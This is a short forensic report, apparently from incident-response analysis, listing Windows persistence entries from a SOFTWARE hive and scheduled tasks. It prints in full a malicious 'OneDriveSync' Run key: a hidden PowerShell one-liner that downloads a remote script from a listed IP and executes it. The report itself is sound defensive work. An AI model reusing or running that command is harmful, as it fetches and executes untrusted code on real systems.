## Persistence Mechanisms Found

**Warning:** Some sources couldn't be examined (NTUSER.DAT hives and SYSTEM registry services CSV not in evidence tree), so this analysis is incomplete.

### Run Keys (from SOFTWARE hive):

1. **SecurityHealth** (Info - Benign)
   - Command: `%windir%\system32\SecurityHealthSystray.exe`
   - Last Write: 2026-03-14T22:58:03
   - Type: Legitimate Windows Security Health system tray icon

2. **OneDriveSync** (HIGH SEVERITY - **MALICIOUS**)
   - Command: `powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.147/s.ps1')"`
   - Last Write: 2026-03-14T22:58:03
   - Type: **MALWARE PERSISTENCE** — Downloads and executes remote PowerShell script from `http://198.51.100.147/s.ps1` using:
     - `-nop`: no profile loading
     - `-w hidden`: hidden window
     - `IEX`: Invoke-Expression (execute downloaded code)

### Scheduled Tasks:

1. **MicrosoftEdgeUpdateTaskMachineCore** (Info - Benign)
   - Legitimate Microsoft Edge automatic update task

### Summary:

**One confirmed malicious persistence entry:** The `OneDriveSync` Run key is a classic living-off-the-land persistence technique masquerading as legitimate software by using a spoofed name. It runs at every user logon and pulls a malicious PowerShell script from a remote server. This is the primary indicator of compromise on this system.